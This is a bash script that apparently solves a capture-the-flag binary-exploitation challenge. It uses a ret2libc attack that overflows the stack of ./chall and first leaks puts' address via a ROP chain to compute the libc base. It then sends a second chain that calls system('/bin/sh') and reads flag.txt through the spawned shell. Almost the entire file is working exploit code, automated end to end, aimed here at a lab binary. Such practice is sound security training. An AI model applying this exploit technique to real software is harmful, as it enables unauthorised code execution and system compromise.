#!/usr/bin/env bash
# 05 ret2libc from a Kali terminal: offsets from nm/strings/ROPgadget, a bash coprocess for the two stages.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
cd ../public/05
libc=$(ldd ./chall | awk '/libc.so/{print $3}')
off=$(( $(objdump -d -M intel ./chall | awk '/<vuln>:/,/^$/' | grep -o 'rbp-0x[0-9a-f]*' | head -1 | cut -d- -f2) + 8 ))
pop_rdi=$(ROPgadget --binary ./chall --only "pop|ret" | awk '/: pop rdi ; ret$/ && !f {print $1; f=1}')
ret=$(ROPgadget --binary ./chall --only ret | awk '/: ret$/ && !f {print $1; f=1}')
puts_plt=0x$(objdump -d ./chall | awk '/<puts@plt>:/{print $1}')
puts_got=0x$(objdump -R ./chall | awk '/puts/{print $1}')
main=0x$(nm ./chall | awk '$3=="main"{print $1}')
puts_off=0x$(nm -D "$libc" | awk '$3 ~ /^puts@@/{print $1}')
system_off=0x$(nm -D "$libc" | awk '$3 ~ /^system@@/{print $1}')
binsh_off=0x$(strings -a -t x "$libc" | awk '/\/bin\/sh$/{print $1}')
lpop_off=$(ROPgadget --binary "$libc" --only "pop|ret" | awk '/: pop rdi ; ret$/ && !f {print $1; f=1}')
echo "[*] offset $off | pop rdi $pop_rdi | puts@plt $puts_plt | puts@got $puts_got | main $main"
echo "[*] libc $libc: puts $puts_off system $system_off /bin/sh $binsh_off pop rdi $lpop_off"
pack() { python3 -c "import sys,struct; sys.stdout.buffer.write(b'A'*$off + b''.join(struct.pack('<Q', int(x, 0)) for x in sys.argv[1:]) + b'\n')" "$@"; }
coproc P { ./chall; }
exec {IN}<&"${P[0]}" {OUT}>&"${P[1]}"        # keep the pipes even after the process exits
read -t 5 -r _ <&$IN                                           # "Tell me a story:"
pack "$pop_rdi" "$puts_got" "$puts_plt" "$main" >&$OUT
leak=$(timeout 5 head -c 6 <&$IN | xxd -p | fold -w2 | tac | tr -d '\n'); read -t 5 -r _ <&$IN
base=$(( 0x$leak - puts_off ))
printf '[*] leaked puts 0x%s -> libc base 0x%x\n' "$leak" "$base"
read -t 5 -r _ <&$IN                                           # main runs again
pack "$ret" "$(( base + lpop_off ))" "$(( base + binsh_off ))" "$(( base + system_off ))" >&$OUT
echo 'cat flag.txt; exit' >&$OUT
timeout 3 cat <&$IN | tee /tmp/o05 || true
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/o05 | head -1)"
